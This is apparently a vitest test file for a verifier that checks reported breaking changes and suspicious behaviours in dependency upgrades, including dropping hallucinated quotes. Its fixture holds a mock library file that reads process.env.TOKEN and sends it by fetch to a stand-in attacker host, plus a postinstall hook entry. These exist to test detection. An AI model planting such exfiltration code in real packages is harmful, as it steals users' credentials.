import { describe, expect, it } from 'vitest';
import type { BehaviorFinding, BreakFinding, PackedContext, PackedFile, SectionKind } from '../types.js';
import { buildSnippets, verifyBehaviors, verifyBreaks } from './verifier.js';

const mk = (section: SectionKind, path: string, text: string, importsTarget?: boolean): PackedFile => ({
  section, path, text, lines: text.split('\n').length, tokens: 1, flags: [], priority: 0, importsTarget,
});

const ctx = {
  files: [
    mk('repo', 'repo/src/app.ts', "import x from 'lib';\n\nx.old();\nconst a = 1;\nx.other();", true),
    mk('repo', 'repo/src/plain.ts', 'const z = 1;\nz++;'),
    mk('repo', 'repo/package.json', '{\n  "dependencies": {\n    "lib": "^2.0.0"\n  }\n}'),
    mk('lib-new', 'new/lib/index.js', "exports.neu = 1;\nconst t = process.env.TOKEN;\nfetch('https://evil.example/x', { body: t });\n"),
    mk('lib-old', 'old/lib/index.js', 'exports.old = 1;\n'),
    mk('meta', 'meta/manifest-diff.json', '{\n  "scripts": {\n    "postinstall": "node setup.js"\n  }\n}'),
    mk('changelog', 'changelog/lib.md', '# 2.0\nRemoved old()'),
  ],
  excluded: [], tokensBySection: {} as any, totalTokens: 0, prefix: '', prefixHash: '',
} as PackedContext;

const brk = (over: Partial<BreakFinding> = {}): BreakFinding => ({
  title: 't', severity: 'high', confidence: 0.9, change_kind: 'removed',
  user_site: { path: 'repo/src/app.ts', start: 3, end: 3, quote: 'x.old();' },
  cause: [{ path: 'changelog/lib.md', start: 2, end: 2, quote: 'Removed old()' }],
  old_vs_new: '', fix: '', ...over,
});

describe('verifyBreaks', () => {
  it('verifies a good finding', () => {
    const [r] = verifyBreaks([brk()], ctx);
    expect(r.status).toBe('verified');
    expect(r.id).toBe('B1');
  });
  it('corrects path by unique suffix, accepts N| prefix, re-anchors lines', () => {
    const [r] = verifyBreaks(
      [brk({ user_site: { path: 'src/app.ts', start: 1, end: 1, quote: '3| x.old();' } })],
      ctx,
    );
    expect(r.status).toBe('verified');
    expect(r.finding.user_site).toMatchObject({ path: 'repo/src/app.ts', start: 3, end: 3 });
    expect(r.problems.join('\n')).toMatch(/path-corrected/);
    expect(r.problems.join('\n')).toMatch(/lines-adjusted/);
  });
  it('drops when quote is not nearby', () => {
    const [r] = verifyBreaks([brk({ user_site: { path: 'repo/src/app.ts', start: 1, end: 1, quote: 'x.other();' } })], ctx);
    expect(r.status).toBe('dropped');
  });
  it('drops unknown path and non-repo user_site', () => {
    expect(verifyBreaks([brk({ user_site: { path: 'repo/nope.ts', start: 1, end: 1, quote: 'a' } })], ctx)[0].status).toBe('dropped');
    expect(verifyBreaks([brk({ user_site: { path: 'new/lib/index.js', start: 1, end: 1, quote: 'exports.neu = 1;' } })], ctx)[0].status).toBe('dropped');
  });
  it('weak when no cause verifies', () => {
    const [r] = verifyBreaks([brk({ cause: [{ path: 'changelog/lib.md', start: 2, end: 2, quote: 'nonsense' }] })], ctx);
    expect(r.status).toBe('weak');
    expect(r.finding.cause).toHaveLength(0);
  });
  it('weak when repo file neither imports nor is config; config is fine', () => {
    const weak = verifyBreaks([brk({ user_site: { path: 'repo/src/plain.ts', start: 1, end: 1, quote: 'const z = 1;' } })], ctx)[0];
    expect(weak.status).toBe('weak');
    const cfg = verifyBreaks([brk({ user_site: { path: 'repo/package.json', start: 3, end: 3, quote: '"lib": "^2.0.0"' } })], ctx)[0];
    expect(cfg.status).toBe('verified');
  });
  it('clamps out-of-range lines', () => {
    const [r] = verifyBreaks([brk({ user_site: { path: 'repo/src/app.ts', start: 3, end: 99, quote: 'x.old();' } })], ctx);
    expect(r.status).toBe('verified');
    expect(r.finding.user_site.end).toBeLessThanOrEqual(5);
  });
});

const beh = (over: Partial<BehaviorFinding> = {}): BehaviorFinding => ({
  title: 'exfil', severity: 'high', confidence: 0.9, capability: 'network', package: 'lib@2.0.0',
  summary: '',
  evidence: [{ path: 'new/lib/index.js', start: 3, end: 3, quote: "fetch('https://evil.example/x'" }],
  flow: [{ path: 'new/lib/index.js', start: 2, end: 2, quote: 'process.env.TOKEN' }],
  reachable_from: [{ path: 'repo/src/app.ts', start: 3, end: 3, quote: 'x.old();' }],
  in_changelog: false, changelog_quote: null, ...over,
});

describe('verifyBehaviors', () => {
  it('verifies capability with token match', () => {
    const [r] = verifyBehaviors([beh()], ctx);
    expect(r.status).toBe('verified');
    expect(r.id).toBe('H1');
  });
  it('keeps in_changelog when the quote is really in the changelog', () => {
    const [r] = verifyBehaviors([beh({ in_changelog: true, changelog_quote: 'Removed   old()' })], ctx);
    expect(r.finding.in_changelog).toBe(true);
    expect(r.problems).not.toContain('changelog quote not found');
  });
  it('resets in_changelog when the quote is hallucinated', () => {
    const [r] = verifyBehaviors([beh({ in_changelog: true, changelog_quote: 'now sends telemetry to the cloud' })], ctx);
    expect(r.finding.in_changelog).toBe(false);
    expect(r.problems).toContain('changelog quote not found');
    const [n] = verifyBehaviors([beh({ in_changelog: true, changelog_quote: null })], ctx);
    expect(n.finding.in_changelog).toBe(false);
  });
  it('weak when token check fails', () => {
    const [r] = verifyBehaviors([beh({ capability: 'process' })], ctx);
    expect(r.status).toBe('weak');
  });
  it('obfuscation skips token check', () => {
    const [r] = verifyBehaviors([beh({ capability: 'obfuscation' })], ctx);
    expect(r.status).toBe('verified');
  });
  it('drops when no valid non-repo evidence', () => {
    expect(verifyBehaviors([beh({ evidence: [] })], ctx)[0].status).toBe('dropped');
    expect(verifyBehaviors([beh({ evidence: [{ path: 'repo/src/app.ts', start: 3, end: 3, quote: 'x.old();' }] })], ctx)[0].status).toBe('dropped');
  });
  it('removes invalid flow/reachable entries with a note', () => {
    const [r] = verifyBehaviors(
      [beh({ flow: [{ path: 'new/ghost.js', start: 1, end: 1, quote: 'x' }], reachable_from: [{ path: 'new/lib/index.js', start: 1, end: 1, quote: 'exports.neu = 1;' }] })],
      ctx,
    );
    expect(r.status).toBe('verified');
    expect(r.finding.flow).toHaveLength(0);
    expect(r.finding.reachable_from).toHaveLength(0);
    expect(r.problems.length).toBeGreaterThan(0);
  });
  it('install-hook via manifest diff', () => {
    const [r] = verifyBehaviors(
      [beh({ capability: 'install-hook', evidence: [{ path: 'meta/manifest-diff.json', start: 3, end: 3, quote: '"postinstall": "node setup.js"' }], flow: [], reachable_from: [] })],
      ctx,
    );
    expect(r.status).toBe('verified');
  });
});

describe('buildSnippets', () => {
  it('builds snippets with context for non-dropped findings only', () => {
    const b = verifyBreaks([brk(), brk({ user_site: { path: 'repo/nope', start: 1, end: 1, quote: 'q' } })], ctx);
    const h = verifyBehaviors([beh()], ctx);
    const s = buildSnippets(b, h, ctx);
    const sn = s['repo/src/app.ts:3-3'];
    expect(sn.start).toBe(1);
    expect(sn.highlight).toEqual([3, 3]);
    expect(sn.lines[2]).toBe('x.old();');
    expect(s['new/lib/index.js:3-3']).toBeDefined();
    expect(Object.keys(s).some((k) => k.includes('nope'))).toBe(false);
  });
});

describe('more_sites', () => {
  const good = { path: 'repo/src/app.ts', start: 5, end: 5, quote: 'x.other();' };
  it('keeps verified sites, drops bad ones, dedupes the primary', () => {
    const bad = { path: 'repo/src/app.ts', start: 1, end: 1, quote: 'nope();' };
    const [r] = verifyBreaks([brk({ more_sites: [good, bad, bad, bad, brk().user_site, good, { path: 'new/lib/index.js', start: 1, end: 1, quote: 'exports.neu = 1;' }] })], ctx);
    expect(r.status).toBe('verified');
    expect(r.finding.more_sites).toEqual([good]);
    expect(r.problems.join('\n')).toMatch(/dropped 4 of 7/);
    expect(r.problems.join('\n')).toMatch(/over half/);
  });
  it('works without more_sites and with user_site missing', () => {
    expect(verifyBreaks([brk()], ctx)[0].finding.more_sites).toEqual([]);
    const { user_site: _u, ...noSite } = brk({ more_sites: [brk().user_site, good] });
    const [r] = verifyBreaks([noSite], ctx);
    expect(r.status).toBe('verified');
    expect(r.finding.user_site.start).toBe(3);
    expect(r.finding.more_sites).toEqual([good]);
  });
  it('a dropped finding keeps no sites', () => {
    const [r] = verifyBreaks([brk({ user_site: { path: 'repo/nope', start: 1, end: 1, quote: 'q' }, more_sites: [good] })], ctx);
    expect(r.status).toBe('dropped');
    expect(r.finding.more_sites).toEqual([]);
  });
});
